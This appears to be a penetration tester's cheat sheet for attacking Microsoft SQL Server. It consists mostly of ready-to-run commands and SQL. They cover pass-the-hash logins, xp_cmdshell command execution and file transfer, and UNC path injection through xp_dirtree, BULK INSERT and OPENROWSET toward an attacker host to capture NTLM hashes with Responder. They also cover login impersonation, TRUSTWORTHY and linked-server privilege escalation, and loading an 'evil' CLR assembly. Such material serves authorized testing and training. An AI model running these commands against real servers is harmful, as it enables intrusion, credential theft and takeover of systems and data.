# MSSQL

MSSQL commonly listens on TCP 1433. Confirm the authentication mode, database access, and whether `xp_cmdshell` is available before attempting execution.

## NetExec Authentication and Information

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<DATABASE>'
```

Pass-the-Hash:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
```

## Command Execution

Command execution uses `xp_cmdshell`:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  -x 'powershell -c Get-Host'
```

## File Operations

Download a file:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --get-file '<REMOTE_FILE>' '<LOCAL_OUTPUT>'
```

Upload a file:

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --put-file '<LOCAL_FILE>' '<REMOTE_PATH>'
```

## Database Queries

```bash
nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  -q 'SELECT @@VERSION'

nxc mssql <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --query 'SELECT name FROM sys.databases'
```

## Notes

* Use `-d '<DATABASE>'` when a query or action must run in a specific database.
* `xp_cmdshell` execution runs in the SQL service context unless a higher-privilege path is found.
* Record the database, query, and returned output together.
* Do not publish connection strings, credentials, or real database contents.

## Default System Databases

| Database | Description |
| :--- | :--- |
| `master` | Tracks all system information for an SQL server instance |
| `model` | Template database for every newly created database |
| `msdb` | Used by SQL Server Agent to schedule jobs & alerts |
| `tempdb` | Stores temporary objects |
| `resource` | Read-only database containing system objects |

## Dangerous Settings

- Clients not enforcing encryption when connecting
- Self-signed certificates (can be spoofed)
- Named pipes enabled
- Weak or default `sa` credentials

## Nmap & Metasploit Footprinting

```bash
sudo nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 <TARGET_IP>
```

Metasploit `mssql_ping`:

```text
use auxiliary/scanner/mssql/mssql_ping
set RHOSTS <TARGET_IP>
run
```

## `impacket-mssqlclient` & Post-Exploitation

```bash
impacket-mssqlclient '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' -windows-auth
```

### `xp_cmdshell` (RCE)

```sql
enable_xp_cmdshell
xp_cmdshell whoami
```

### UNC Path Injection (`xp_dirtree` / `BULK INSERT` / `OPENROWSET`)

Capture NetNTLMv2 hash with Responder:

```bash
sudo responder -I <INTERFACE>
```

```sql
xp_dirtree //<ATTACKER_IP>/doesnotexists
EXEC master.sys.xp_dirtree '\\<ATTACKER_IP>\share', 1, 1;
EXEC xp_fileexist '\\<ATTACKER_IP>\share\file.txt';
BULK INSERT tempdb..test FROM '\\<ATTACKER_IP>\share\file.txt';
SELECT * FROM OPENROWSET(BULK '\\<ATTACKER_IP>\share\test.txt', SINGLE_CLOB) AS tmp;
```

### File Existence Check

```sql
xp_fileexist 'C:\'
SELECT * FROM sys.dm_os_file_exists ('adsnt.dll')
```

---

## AD & Privilege Escalation Paths

### Enumeration Queries & `PowerUpSQL`

```sql
SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER('sysadmin');
SELECT name, type_desc, is_disabled FROM sys.server_principals;
SELECT name, is_trustworthy_on, suser_sname(owner_sid) AS owner FROM sys.databases;
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
```

```powershell
Import-Module .\PowerUpSQL.ps1
Get-SQLInstanceDomain -Verbose
Get-SQLInstanceBroadcast -Verbose
Get-SQLInstanceScanUDP -Verbose
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Verbose
Get-SQLServerInfo -Instance '<TARGET_HOST>\<INSTANCE>'
```

### Login Impersonation (`EXECUTE AS`)

```sql
SELECT DISTINCT b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';

EXECUTE AS LOGIN = 'sa';
SELECT IS_SRVROLEMEMBER('sysadmin');
REVERT;
```

```powershell
Invoke-SQLAuditPrivImpersonateLogin -Instance '<INSTANCE>' -Verbose
Invoke-SQLEscalatePriv -Instance '<INSTANCE>' -Verbose
```

### `TRUSTWORTHY` Database Abuse

```sql
USE <TRUSTWORTHY_DB>;
CREATE PROCEDURE sp_escalate WITH EXECUTE AS OWNER AS
BEGIN
  EXEC sp_addsrvrolemember '<DOMAIN>\<USERNAME>', 'sysadmin';
END;
EXEC sp_escalate;
```

### Linked Server Attacks & Double-Hop Crawling

```sql
EXEC sp_linkedservers;
EXEC sp_helplinkedsrvlogin;
SELECT * FROM OPENQUERY([<LINKED_SERVER>], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')');
EXEC ('EXEC sp_configure ''show advanced options'', 1; RECONFIGURE; EXEC sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [<LINKED_SERVER>];
EXEC ('EXEC xp_cmdshell ''whoami''') AT [<LINKED_SERVER>];

-- Double hop (A -> B -> C)
SELECT * FROM OPENQUERY([<SERVER_B>], 'SELECT * FROM OPENQUERY([<SERVER_C>], ''SELECT SYSTEM_USER'')');
EXEC ('EXEC (''EXEC xp_cmdshell ''''whoami'''''') AT [<SERVER_C>]') AT [<SERVER_B>];
```

```powershell
Get-SQLServerLinkCrawl -Instance '<INSTANCE>' -Verbose
Get-SQLServerLinkCrawl -Instance '<INSTANCE>' -Query 'EXEC xp_cmdshell ''whoami'''
```

### CLR Assembly Execution (`sysadmin`)

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'clr enabled', 1; RECONFIGURE;
EXEC sp_configure 'clr strict security', 0; RECONFIGURE;
CREATE ASSEMBLY evil FROM 0x4D5A... WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE [dbo].[cmd_exec] @execCommand NVARCHAR(4000) AS EXTERNAL NAME [evil].[StoredProcedures].[cmd_exec];
EXEC cmd_exec 'whoami';
```

```powershell
Invoke-SQLOSCmdCLR -Instance '<INSTANCE>' -Command 'whoami' -Verbose
```
